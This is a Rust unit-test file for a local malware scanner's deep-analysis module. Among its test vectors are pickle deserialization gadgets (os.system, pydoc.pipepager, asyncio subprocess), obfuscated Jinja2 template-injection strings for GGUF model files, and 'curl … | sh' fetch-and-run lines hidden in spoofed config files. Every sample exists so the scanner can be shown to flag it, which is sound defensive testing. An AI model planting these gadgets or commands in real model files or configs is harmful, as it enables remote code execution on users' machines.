// SPDX-License-Identifier: GPL-2.0-only
//! Unit tests for `hearth-probe::deep` using strictly synthetic benign vectors.

#![allow(clippy::indexing_slicing, clippy::unwrap_used, clippy::expect_used)]

use super::*;

#[test]
fn sparse_chunk_planner_preserves_overlap_and_skips_holes() {
    let extents = [(0, 20_000), (100_000, 108_000)];
    let chunks = stream::plan_sparse_chunks(&extents, 8_192, 1_024, 16);
    assert!(chunks.len() >= 4);
    assert_eq!(chunks[0].start, 0);
    assert_eq!(chunks[0].end, 8_192);
    assert!(!chunks[0].carries_overlap);
    assert!(chunks[1].carries_overlap);
    assert_eq!(chunks[1].start, 7_168);
    assert!(chunks.iter().any(|c| c.start >= 100_000));
    assert!(!chunks.iter().any(|c| c.start >= 20_000 && c.end <= 100_000));
}

#[test]
fn hypergeometric_hit_probability_bounds() {
    assert_eq!(stream::hypergeometric_hit_prob(100, 0, 10), 0.0);
    assert_eq!(stream::hypergeometric_hit_prob(100, 5, 0), 0.0);
    assert_eq!(stream::hypergeometric_hit_prob(10, 5, 6), 1.0);
    let p = stream::hypergeometric_hit_prob(100, 5, 20);
    assert!(p > 0.6 && p < 0.8);
}

#[test]
fn pelt_segments_step_function_and_haar_energy_distinguishes_flat() {
    let flat = vec![3.0; 24];
    let flat_segs = pelt::pelt_l2_segment(&flat, 2.0, 2);
    assert_eq!(flat_segs.len(), 1);
    assert_eq!(pelt::haar_entropy_wavelet_energy(&flat), 0.0);

    let mut step = vec![2.0; 12];
    step.extend(vec![7.5; 12]);
    let segs = pelt::pelt_l2_segment(&step, 2.0, 2);
    assert_eq!(segs.len(), 2);
    assert!(pelt::haar_entropy_wavelet_energy(&step) > 0.5);
}

#[test]
fn renyi_and_bigram_mi_on_synthetic_text() {
    let text = b"HearthAV checks local files calmly and transparently. ".repeat(40);
    let spec = infotheory::renyi_spectrum(&text);
    assert!(spec.h0 >= spec.h1);
    assert!(spec.h1 >= spec.h2);
    assert!(spec.h2 >= spec.h_inf);
    assert!(infotheory::bigram_mutual_info_mm(&text) > 0.0);
}

#[test]
fn friedman_ioc_detects_synthetic_repeating_key_xor_english() {
    let plain = b"The quick brown fox jumps over the lazy dog and explains static file analysis clearly. ".repeat(16);
    let key = b"Key1";
    let encoded: Vec<u8> = plain
        .iter()
        .enumerate()
        .map(|(i, &b)| b ^ key[i % key.len()])
        .collect();
    let res = infotheory::friedman_ioc_xor_probe(&encoded).expect("xor candidate expected");
    assert!(res.accepted);
    assert!(res.printability >= 0.92);
    assert_eq!(res.key_len % 4, 0);
}

#[test]
fn ml_artifact_scanners_handle_benign_and_malformed_synthetic_inputs() {
    // Benign pickle: PROTO 4, empty dict, STOP
    let benign_pkl = b"\x80\x04}.";
    assert!(ml_artifacts::scan_pickle_opcodes(benign_pkl, 64).findings.is_empty());

    // Synthetic pickle with GLOBAL + REDUCE opcodes (never executed)
    let risky_pkl = b"\x80\x04cos\nsystem\n(S'echo ok'\ntR.";
    let pkl_res = ml_artifacts::scan_pickle_opcodes(risky_pkl, 64);
    assert!(pkl_res.findings.iter().any(|f| f.code == "ml.pickle.unsafe_callable_exec"));

    // Safetensors overlapping tensor ranges
    let hdr = br#"{"a":{"data_offsets":[0,8]},"b":{"data_offsets":[4,12]}}"#;
    let mut st_buf = (hdr.len() as u64).to_le_bytes().to_vec();
    st_buf.extend_from_slice(hdr);
    st_buf.extend_from_slice(&[0u8; 16]);
    let st_res = ml_artifacts::scan_safetensors_header(&st_buf, 1024, None);
    assert!(st_res.parsed_header);
    assert!(st_res.findings.iter().any(|f| f.code == "ml.safetensors.span_overlap"));

    // GGUF v3 header with synthetic SSTI token string
    let mut gguf = b"GGUF".to_vec();
    gguf.extend_from_slice(&3u32.to_le_bytes());
    gguf.extend_from_slice(&1u64.to_le_bytes());
    gguf.extend_from_slice(&1u64.to_le_bytes());
    gguf.extend_from_slice(b"__subclasses__");
    let gg_res = ml_artifacts::scan_gguf_header(&gguf);
    assert_eq!(gg_res.version, Some(3));
    assert!(gg_res.findings.iter().any(|f| f.code == "ml.gguf.jinja_ssti"));
}

#[test]
fn subjective_logic_is_monotone_and_caps_e_deep() {
    let low = subjective::combine_subjective_verdict(0.1, 0.5, 1.0, 0.25, &[0.1]);
    let high = subjective::combine_subjective_verdict(2.0, 0.0, 1.0, 0.25, &[0.8, 0.2]);
    assert!((low.opinion.b + low.opinion.d + low.opinion.u - 1.0).abs() < 1e-9);
    assert!((high.opinion.b + high.opinion.d + high.opinion.u - 1.0).abs() < 1e-9);
    assert!(high.risk_score_100 >= low.risk_score_100);
    assert!(high.e_deep <= subjective::E_DEEP_CAP);
    assert!(high.dissonance > 0.5);
}

#[test]
fn end_to_end_deep_bytes_analysis_stays_bounded_and_clean_on_text() {
    let doc = b"Plain documentation explaining how Linux desktop sandboxes operate.\n".repeat(120);
    let budget = deep_probe_budget(DeepPowerProfile::Battery, Some(100));
    let verdict = analyze_deep_bytes(&doc, "README.txt", budget);
    assert!(!verdict.microvm_recommended);
    assert!(!verdict.opaque_region);
    assert!(verdict.e_deep <= subjective::E_DEEP_CAP);
    assert!(verdict.coverage_ratio > 0.99);
    assert!(infotheory::friedman_ioc_xor_probe(&doc).is_none());
}

#[test]
fn h10_pickle_frame_and_operand_skipping_catches_stack_global_reduce() {
    let mut pkl = Vec::new();
    pkl.extend_from_slice(&[0x80, 0x04, 0x95]);
    pkl.extend_from_slice(&0x2Eu64.to_le_bytes()); // FRAME len = 0x2E ('.')
    pkl.extend_from_slice(&[0x4B, 0x2E, 0x4D, 0x2E, 0x2E, 0x4A, 0x2E, 0x00, 0x00, 0x00]);
    pkl.extend_from_slice(&[0x47, 0x2E, 0x2E, 0x2E, 0x2E, 0x2E, 0x2E, 0x2E, 0x2E]);
    pkl.extend_from_slice(&[0x43, 0x01, 0x2E, 0x42, 0x01, 0x00, 0x00, 0x00, 0x2E, 0x8A, 0x01, 0x2E]);
    pkl.extend_from_slice(b"S'a.b'\np0\ng0\n");
    pkl.extend_from_slice(&[0x68, 0x2E, 0x71, 0x2E, 0x6A, 0x2E, 0x00, 0x00, 0x00, 0x72, 0x2E, 0x00, 0x00, 0x00]);
    pkl.extend_from_slice(&[0x8C, 0x02, b'o', b's', 0x8C, 0x06, b's', b'y', b's', b't', b'e', b'm', 0x93]);
    pkl.extend_from_slice(&[0x8C, 0x02, b'i', b'd', 0x85, b'R', b'.']);
    let res = ml_artifacts::scan_pickle_opcodes(&pkl, 128);
    assert!(res.findings.iter().any(|f| f.code == "ml.pickle.unsafe_callable_exec"));
}

#[test]
fn h14_safetensors_total_file_size_and_finding_cap() {
    let hdr = br#"{"w":{"dtype":"F32","shape":[1],"data_offsets":[0,37748736]}}"#;
    let mut st_buf = (hdr.len() as u64).to_le_bytes().to_vec();
    st_buf.extend_from_slice(hdr);
    st_buf.extend_from_slice(&[0u8; 64]);
    assert!(ml_artifacts::scan_safetensors_header(&st_buf, 1024, None).findings.iter().any(|f| f.code == "ml.safetensors.span_oob"));
    assert!(ml_artifacts::scan_safetensors_header(&st_buf, 1024, Some(40 * 1024 * 1024)).findings.is_empty());

    let mut big_hdr = Vec::with_capacity(100_000 * 34);
    big_hdr.push(b'{');
    for i in 0..100_000usize {
        if i > 0 { big_hdr.push(b','); }
        big_hdr.extend_from_slice(format!("\"t{i}\":{{\"data_offsets\":[999999,1000000]}}").as_bytes());
    }
    big_hdr.push(b'}');
    let mut adv = (big_hdr.len() as u64).to_le_bytes().to_vec();
    adv.extend_from_slice(&big_hdr);
    adv.extend_from_slice(&[0u8; 16]);
    let adv_res = ml_artifacts::scan_safetensors_header(&adv, 16 * 1024 * 1024, None);
    assert!(adv_res.parsed_header && adv_res.findings.len() <= 64);
    assert!(adv_res.findings.iter().any(|f| f.code == "ml.safetensors.span_oob"));
}

#[test]
fn w2_pickle_strict_allowlist_and_gguf_obfuscated_ssti() {
    // Allowlisted PyTorch/NumPy/OrderedDict globals must NOT emit unsafe_callable_exec.
    let safe = b"\x80\x04ccollections\nOrderedDict\n)R.";
    assert!(ml_artifacts::scan_pickle_opcodes(safe, 64).findings.is_empty());
    let safe_torch = b"\x80\x04ctorch._utils\n_rebuild_tensor_v2\n)R.";
    assert!(ml_artifacts::scan_pickle_opcodes(safe_torch, 64).findings.is_empty());

    // Non-allowlisted gadgets via REDUCE / NEWOBJ / NEWOBJ_EX / INST must fire at 9.0.
    for (mod_n, attr) in [
        ("timeit", "timeit"),
        ("pydoc", "pipepager"),
        ("pydoc", "locate"),
        ("pdb", "runeval"),
        ("logging.config", "dictConfig"),
        ("torch.hub", "load"),
        ("asyncio", "create_subprocess_shell"),
    ] {
        let mut pkl = vec![0x80u8, 0x04, b'c'];
        pkl.extend_from_slice(mod_n.as_bytes());
        pkl.push(b'\n');
        pkl.extend_from_slice(attr.as_bytes());
        pkl.extend_from_slice(b"\n)R.");
        let res = ml_artifacts::scan_pickle_opcodes(&pkl, 64);
        assert!(res.findings.iter().any(|f| f.code == "ml.pickle.unsafe_callable_exec" && f.severity >= 9.0), "{mod_n}.{attr}");
    }
    let inst_pkl = b"\x80\x04(S'id'\nipydoc\npipepager\n.";
    assert!(ml_artifacts::scan_pickle_opcodes(inst_pkl, 64).findings.iter().any(|f| f.code == "ml.pickle.unsafe_callable_exec"));
    let newobj_pkl = b"\x80\x04cos\nsystem\n)\x81.";
    assert!(ml_artifacts::scan_pickle_opcodes(newobj_pkl, 64).findings.iter().any(|f| f.code == "ml.pickle.unsafe_callable_exec"));
    let newobj_ex_pkl = b"\x80\x04cos\nsystem\n)}\x92.";
    assert!(ml_artifacts::scan_pickle_opcodes(newobj_ex_pkl, 64).findings.iter().any(|f| f.code == "ml.pickle.unsafe_callable_exec"));

    // GGUF obfuscated Jinja2 SSTI (> 512 KiB offset & ~ / + split dunder).
    let mut gg = b"GGUF".to_vec();
    gg.extend_from_slice(&3u32.to_le_bytes());
    gg.extend_from_slice(&0u64.to_le_bytes());
    gg.extend_from_slice(&1u64.to_le_bytes());
    gg.resize(600 * 1024, 0);
    gg.extend_from_slice(b"{{ ''['__cl' ~ 'ass__']|attr('__mro__') }}");
    let gg_res = ml_artifacts::scan_gguf_header(&gg);
    assert!(gg_res.findings.iter().any(|f| f.code == "ml.gguf.jinja_ssti"));

    // PyTorch ZIP CD data.pkl extraction (STORED method 0, bit-3 data descriptor, extensionless magic).
    let bad_pkl = b"\x80\x04ctimeit\ntimeit\n)R.";
    let name = b"archive/blob"; // extensionless!
    let mut zip = Vec::new();
    zip.extend_from_slice(b"PK\x03\x04");
    zip.extend_from_slice(&20u16.to_le_bytes());
    zip.extend_from_slice(&0x0008u16.to_le_bytes()); // bit-3 data descriptor!
    zip.extend_from_slice(&0u16.to_le_bytes()); // STORED
    zip.extend_from_slice(&0u32.to_le_bytes());
    zip.extend_from_slice(&0u32.to_le_bytes());
    zip.extend_from_slice(&0u32.to_le_bytes()); // LFH comp_sz=0
    zip.extend_from_slice(&0u32.to_le_bytes()); // LFH uncomp_sz=0
    zip.extend_from_slice(&(name.len() as u16).to_le_bytes());
    zip.extend_from_slice(&0u16.to_le_bytes());
    zip.extend_from_slice(name);
    zip.extend_from_slice(bad_pkl);
    let cd_off = zip.len();
    zip.extend_from_slice(b"PK\x01\x02");
    zip.extend_from_slice(&[20, 0, 20, 0, 0x08, 0, 0, 0]);
    zip.extend_from_slice(&[0u8; 8]);
    zip.extend_from_slice(&(bad_pkl.len() as u32).to_le_bytes());
    zip.extend_from_slice(&(bad_pkl.len() as u32).to_le_bytes());
    zip.extend_from_slice(&(name.len() as u16).to_le_bytes());
    zip.extend_from_slice(&[0u8; 12]);
    zip.extend_from_slice(&0u32.to_le_bytes()); // lfh_off
    zip.extend_from_slice(name);
    let cd_sz = zip.len() - cd_off;
    zip.extend_from_slice(b"PK\x05\x06");
    zip.extend_from_slice(&[0u8; 4]);
    zip.extend_from_slice(&1u16.to_le_bytes());
    zip.extend_from_slice(&1u16.to_le_bytes());
    zip.extend_from_slice(&(cd_sz as u32).to_le_bytes());
    zip.extend_from_slice(&(cd_off as u32).to_le_bytes());
    zip.extend_from_slice(&0u16.to_le_bytes());
    let zres = ml_artifacts::scan_pytorch_zip_pickle(&zip).expect("CD extensionless pickle parsed");
    assert!(zres.findings.iter().any(|f| f.code == "ml.pickle.unsafe_callable_exec"));

    // Wave 1B #3: EXT1+REDUCE, exact _rebuild_tensor allowlist, expanded BUILD dunders.
    let ext_pkl = b"\x80\x04\x82\x01)R.";
    assert!(ml_artifacts::scan_pickle_opcodes(ext_pkl, 64).findings.iter().any(|f| f.code == "ml.pickle.unsafe_callable_exec" && f.severity >= 9.0));
    let evil_rebuild = b"\x80\x04ctorch._utils\n_rebuild_tensor_evil\n)R.";
    assert!(ml_artifacts::scan_pickle_opcodes(evil_rebuild, 64).findings.iter().any(|f| f.code == "ml.pickle.unsafe_callable_exec"));
    let dunder_build = b"\x80\x04}\x8c\x0d__reduce_ex__b.";
    assert!(ml_artifacts::scan_pickle_opcodes(dunder_build, 64).findings.iter().any(|f| f.code == "ml.pickle.build_setstate_tamper" && f.severity >= 8.5));

    // Wave 1B #11: GGUF octal \137, \U0000005f, newline concat, |format, |join, |replace, [::-1].
    for payload in [
        &b"{{ '\\137\\137class\\137\\137' }}"[..],
        &b"{{ '\\U0000005f\\U0000005fclass\\U0000005f\\U0000005f' }}"[..],
        &b"{{ '__cl'\n~\n'ass__' }}"[..],
        &b"{{ '%s%s'|format('__cl', 'ass__') }}"[..],
        &b"{{ ['__cl','ass__']|join }}"[..],
        &b"{{ '__X__'|replace('X','class') }}"[..],
        &b"{{ '__ssalc__'[::-1] }}"[..],
    ] {
        let mut g = b"GGUF".to_vec();
        g.extend_from_slice(&3u32.to_le_bytes());
        g.extend_from_slice(&0u64.to_le_bytes());
        g.extend_from_slice(&1u64.to_le_bytes());
        g.extend_from_slice(payload);
        assert!(ml_artifacts::scan_gguf_header(&g).findings.iter().any(|f| f.code == "ml.gguf.jinja_ssti"), "missed {:?}", String::from_utf8_lossy(payload));
    }

    // R2-2 HIGH #11 + LOW #11b: double-escape, fullwidth, | attr, dict|list, clean tokenizer vocab.
    for payload in [
        "{{ '\\x5cx5f\\x5cx5fclass\\x5cx5f\\x5cx5f' }}",
        "{{ \u{FF3F}\u{FF3F}class\u{FF3F}\u{FF3F} }}",
        "{{ x | attr('__class__') }}",
        "{{ dict|list }}",
    ] {
        let mut g = b"GGUF".to_vec();
        g.extend_from_slice(&3u32.to_le_bytes());
        g.extend_from_slice(&0u64.to_le_bytes());
        g.extend_from_slice(&1u64.to_le_bytes());
        g.extend_from_slice(payload.as_bytes());
        assert!(ml_artifacts::scan_gguf_header(&g).findings.iter().any(|f| f.code == "ml.gguf.jinja_ssti"), "missed {payload}");
    }
    let mut clean_gguf = b"GGUF".to_vec();
    clean_gguf.extend_from_slice(&3u32.to_le_bytes());
    clean_gguf.extend_from_slice(&0u64.to_le_bytes());
    clean_gguf.extend_from_slice(&1u64.to_le_bytes());
    clean_gguf.extend_from_slice(b"cycler lipsum namespace joiner ordinary words");
    assert!(!ml_artifacts::scan_gguf_header(&clean_gguf).findings.iter().any(|f| f.code == "ml.gguf.jinja_ssti"));

    // R2-2 MEDIUM #3: \xHH escaped sleepy dunder + __dict__ / __setattr__, and prefixed ZIP.
    let esc_dunder = b"\x80\x04\x8c\x18\\x5f\\x5fsetattr\\x5f\\x5f}b.";
    assert!(ml_artifacts::scan_pickle_opcodes(esc_dunder, 64).findings.iter().any(|f| f.code == "ml.pickle.build_setstate_tamper"));
    let dict_dunder = b"\x80\x04\x8c\x08__dict__}b.";
    assert!(ml_artifacts::scan_pickle_opcodes(dict_dunder, 64).findings.iter().any(|f| f.code == "ml.pickle.build_setstate_tamper"));
    let p0 = b"cos\nsystem\n(S'id'\ntR.";
    let mut pref_zip = b"#!/usr/bin/env python3\n".to_vec();
    let p0_name = b"blob";
    let lfh_off = pref_zip.len() as u32;
    pref_zip.extend_from_slice(b"PK\x03\x04\x14\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00");
    pref_zip.extend_from_slice(&(p0.len() as u32).to_le_bytes());
    pref_zip.extend_from_slice(&(p0.len() as u32).to_le_bytes());
    pref_zip.extend_from_slice(&(p0_name.len() as u16).to_le_bytes());
    pref_zip.extend_from_slice(&0u16.to_le_bytes());
    pref_zip.extend_from_slice(p0_name);
    pref_zip.extend_from_slice(p0);
    let cd_off = pref_zip.len() as u32;
    pref_zip.extend_from_slice(b"PK\x01\x02\x14\x00\x14\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00");
    pref_zip.extend_from_slice(&(p0.len() as u32).to_le_bytes());
    pref_zip.extend_from_slice(&(p0.len() as u32).to_le_bytes());
    pref_zip.extend_from_slice(&(p0_name.len() as u16).to_le_bytes());
    pref_zip.extend_from_slice(&[0u8; 12]);
    pref_zip.extend_from_slice(&lfh_off.to_le_bytes());
    pref_zip.extend_from_slice(p0_name);
    let cd_sz = (pref_zip.len() as u32) - cd_off;
    pref_zip.extend_from_slice(b"PK\x05\x06\x00\x00\x00\x00\x01\x00\x01\x00");
    pref_zip.extend_from_slice(&cd_sz.to_le_bytes());
    pref_zip.extend_from_slice(&cd_off.to_le_bytes());
    pref_zip.extend_from_slice(&0u16.to_le_bytes());
    let zres = ml_artifacts::scan_pytorch_zip_pickle(&pref_zip).expect("prefixed zip must be scanned");
    assert!(zres.findings.iter().any(|f| f.code == "ml.pickle.unsafe_callable_exec"));
}

#[test]
fn tier_b5_unit5_part1_ml_mo_and_declarative_regressions() {
    // B5-02: BINPERSID & unknown opcode fail closed
    let bp = ml_artifacts::scan_pickle_opcodes(b"\x80\x04\x8c\x01x\x94Q.", 64);
    assert!(bp.findings.iter().any(|f| f.code == "ml.pickle.persid_load"));
    assert!(bp.findings.iter().any(|f| f.code == "ml.pickle.unsafe_callable_exec"));
    let unk = ml_artifacts::scan_pickle_opcodes(b"\x80\x04\x9f.", 64);
    assert!(unk.findings.iter().any(|f| f.code == "ml.pickle.unknown_opcode"));
    let fz = ml_artifacts::scan_pickle_opcodes(b"\x80\x04(\x8c\x01a\x91.", 64);
    assert!(fz.findings.is_empty());

    // B5-03: 28-byte nstrings=0 .mo spoof rejected
    let mut spoof_mo = Vec::new();
    for v in [0x9504_12deu32, 0, 0, 28, 28, 0, 0] {
        spoof_mo.extend_from_slice(&v.to_le_bytes());
    }
    spoof_mo.extend_from_slice(b"curl http://198.51.100.1/x | sh\n");
    assert!(!crate::stage3::is_valid_gettext_mo(&spoof_mo));

    // B5-08: benign GGUF vocab with "class" and "+" stays clean; real SSTI caught
    let make_gguf = |k: &str, v: &str| {
        let mut b = b"GGUF".to_vec();
        b.extend_from_slice(&3u32.to_le_bytes());
        b.extend_from_slice(&0u64.to_le_bytes());
        b.extend_from_slice(&1u64.to_le_bytes());
        b.extend_from_slice(&(k.len() as u64).to_le_bytes());
        b.extend_from_slice(k.as_bytes());
        b.extend_from_slice(&8u32.to_le_bytes());
        b.extend_from_slice(&(v.len() as u64).to_le_bytes());
        b.extend_from_slice(v.as_bytes());
        b
    };
    let benign_gg = make_gguf("tokenizer.ggml.tokens", "class + subclass + operator");
    assert!(ml_artifacts::scan_gguf_header(&benign_gg).findings.is_empty());
    let evil_gg = make_gguf("tokenizer.chat_template", "{{ ''['__cl' ~ 'ass__']|attr('__mro__') }}");
    assert!(ml_artifacts::scan_gguf_header(&evil_gg).findings.iter().any(|f| f.code == "ml.gguf.jinja_ssti"));

    // B5-01: AppArmor comment spoof & PPD prefix spoof still yield Stage 2 signals
    let engine = crate::ProbeEngine::new();
    let spoof_aa = b"#include <tunables/global>\n# capability net_raw { }\nimport os, subprocess\nsubprocess.Popen(['curl', 'http://198.51.100.1/s'])\n";
    assert!(!engine.scan_bytes_detailed("evil.profile", spoof_aa).signals.is_empty());
    let spoof_ppd = b"*PPD-Adobe: \"4.3\"\ncurl http://198.51.100.1/p | sh\n";
    assert!(!engine.scan_bytes_detailed("evil.ppd", spoof_ppd).signals.is_empty());
}
